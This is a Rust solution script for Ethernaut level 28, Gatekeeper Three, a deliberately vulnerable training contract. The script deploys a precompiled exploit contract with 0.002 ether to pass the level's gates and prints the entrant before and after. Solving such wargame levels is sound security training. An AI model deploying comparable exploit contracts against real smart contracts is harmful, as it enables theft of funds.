//! Ethernaut 28 — Gatekeeper Three.
//!
//! Goal: Pass the gates of `GatekeeperThree`, which uses a `SimpleTrick`
//! helper, and register your offender account as its `entrant`.
//!
//! https://github.com/OpenZeppelin/ethernaut/blob/d05643a/contracts/src/levels/GatekeeperThree.sol

use alloy::primitives::U256;
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl28_gatekeeper_three::*;

pub struct Exploit;

alloy::sol!(
    #[sol(rpc)]
    Gatekeeper3Exploit,
    "out/GatekeeperThreeExploit.sol/GatekeeperThreeExploit.json"
);

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let gatekeeper =
            GatekeeperThree::new(target.address, offender.provider());
        let entrant = gatekeeper.entrant().call().await?;
        println!("entrant before: {entrant}; offender: {}", offender.address());

        let exploit = Gatekeeper3Exploit::deploy_builder(
            offender.provider(),
            target.address,
        )
        .value(U256::from(2) * U256::from(10).pow(U256::from(15)))
        .deploy()
        .await?;

        let entrant = gatekeeper.entrant().call().await?;
        println!("entrant after: {entrant}; exploit: {exploit}");

        Ok(())
    }
}
